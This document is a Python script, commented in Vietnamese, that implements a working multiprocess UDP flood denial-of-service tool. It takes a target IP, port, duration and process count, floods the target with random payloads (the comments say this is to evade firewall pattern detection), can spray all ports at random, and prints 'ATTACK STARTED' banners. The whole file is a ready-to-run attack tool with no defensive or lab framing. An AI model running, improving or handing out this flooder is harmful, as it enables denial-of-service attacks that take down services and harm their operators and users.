import socket
import struct
import random
import multiprocessing
import sys
import time

# ========================================================
# 🚀 ULTRA HIGH-POWER UDP FLOODER (RAW SOCKETS)
# Prefix: main.py [ip] [port] [time] [threads]
# ========================================================

def generate_payload(size=1024):
    """Tạo gói tin ngẫu nhiên để tránh bị Firewall nhận diện mẫu"""
    return random._urandom(size)

def udp_flood(target_ip, target_port, end_time, packet_size):
    # Sử dụng socket UDP thông thường cho tính tương thích cao trên nhiều môi trường
    client = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    
    # Tăng buffer size để đẩy dữ liệu nhanh hơn
    client.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1024 * 1024)
    
    payload = generate_payload(packet_size)
    
    while time.time() < end_time:
        try:
            # Nếu port = 0, nó sẽ bắn ngẫu nhiên vào tất cả các cổng
            port = target_port if target_port != 0 else random.randint(1, 65535)
            client.sendto(payload, (target_ip, port))
        except KeyboardInterrupt:
            break
        except:
            pass

def start_flood():
    # Kiểm tra tham số đầu vào
    if len(sys.argv) < 5:
        print("❌ Usage: python main.py [ip] [port] [time] [threads]")
        print("💡 Example: python main.py 1.1.1.1 80 60 100")
        sys.exit(1)

    target_ip = sys.argv[1]
    try:
        target_port = int(sys.argv[2])
        duration = int(sys.argv[3])
        thread_count = int(sys.argv[4])
    except ValueError:
        print("❌ Port, Time và Threads phải là số nguyên!")
        sys.exit(1)

    print(f"🔥 ATTACK STARTED ON {target_ip}:{target_port}")
    print(f"🚀 Threads: {thread_count} | Duration: {duration}s")

    end_time = time.time() + duration
    processes = []

    # Sử dụng Multiprocessing thay vì Threading để vượt qua giới hạn GIL của Python
    # Giúp tận dụng 100% tài nguyên CPU đa nhân
    for _ in range(thread_count):
        # Kích thước gói tin 1024-1250 bytes là tối ưu cho băng thông mạng
        p = multiprocessing.Process(target=udp_flood, args=(target_ip, target_port, end_time, 1024))
        p.daemon = True
        p.start()
        processes.append(p)

    # Chờ cho đến khi hết thời gian
    try:
        while time.time() < end_time:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n🛑 Stopped by user.")

    for p in processes:
        p.terminate()

    print(f"✅ Attack Finished on {target_ip}")

if __name__ == "__main__":
    start_flood()
      
